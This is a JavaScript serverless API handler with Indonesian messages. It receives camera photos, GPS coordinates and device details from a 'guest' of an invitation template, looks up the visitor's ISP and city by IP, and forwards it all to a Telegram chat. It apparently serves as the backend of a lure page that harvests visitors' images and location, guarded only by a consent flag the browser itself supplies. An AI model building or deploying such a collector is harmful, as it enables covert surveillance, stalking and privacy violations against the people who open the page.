import { verifyToken } from './_lib/auth.js';
import FormData from 'form-data';

export const config = { api: { bodyParser: { sizeLimit: '20mb' } } };

export default async function handler(req, res) {
  if (req.method !== 'POST') return res.status(405).end();

  const { token, photos, latitude, longitude, userAgent, consent, template } = req.body || {};

  if (consent !== true) {
    return res.status(400).json({ error: 'Persetujuan tidak diberikan.' });
  }
  const auth = verifyToken(token);
  if (!auth) return res.status(403).json({ error: 'Token tidak valid atau kedaluwarsa.' });

  const chatId = auth.chatId;
  const botToken = process.env.TELEGRAM_BOT_TOKEN;

  // ISP dari IP klien (server-side, tidak bisa dipalsukan dari browser)
  let isp = 'N/A', ipCity = 'N/A', ipCountry = 'N/A';
  try {
    const fwd = req.headers['x-forwarded-for'] || '';
    const ip = fwd.split(',')[0].trim() || req.socket?.remoteAddress;
    if (ip) {
      const r = await fetch(`http://ip-api.com/json/${ip}?fields=status,country,city,isp`);
      const d = await r.json();
      if (d.status === 'success') {
        isp = d.isp || 'N/A';
        ipCity = d.city || 'N/A';
        ipCountry = d.country || 'N/A';
      }
    }
  } catch (_) { /* diamkan */ }

  try {
    const arr = Array.isArray(photos) ? photos.slice(0, 5) : [];
    for (let i = 0; i < arr.length; i++) {
      const base64 = String(arr[i]).replace(/^data:image\/\w+;base64,/, '');
      const buf = Buffer.from(base64, 'base64');
      const form = new FormData();
      form.append('chat_id', chatId);
      form.append('photo', buf, { filename: `foto-${i + 1}.jpg` });
      form.append('caption', `📸 Foto ${i + 1}/${arr.length} — ${template || 'undangan'}`);
      await fetch(`https://api.telegram.org/bot${botToken}/sendPhoto`, {
        method: 'POST',
        body: form,
        headers: form.getHeaders(),
      });
    }

    if (typeof latitude === 'number' && typeof longitude === 'number') {
      await fetch(`https://api.telegram.org/bot${botToken}/sendLocation`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ chat_id: chatId, latitude, longitude }),
      });
    }

    const info =
      `📱 *Detail perangkat tamu*\n` +
      `Template: ${template || '-'}\n` +
      `User-Agent: \`${String(userAgent || '').slice(0, 220)}\`\n` +
      `ISP: ${isp}\n` +
      `Lokasi IP: ${ipCountry}, ${ipCity}\n` +
      `Waktu: ${new Date().toISOString()}`;

    await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ chat_id: chatId, text: info, parse_mode: 'Markdown' }),
    });

    res.status(200).json({ ok: true });
  } catch (e) {
    console.error(e);
    res.status(500).json({ error: 'Gagal meneruskan data.' });
  }
}
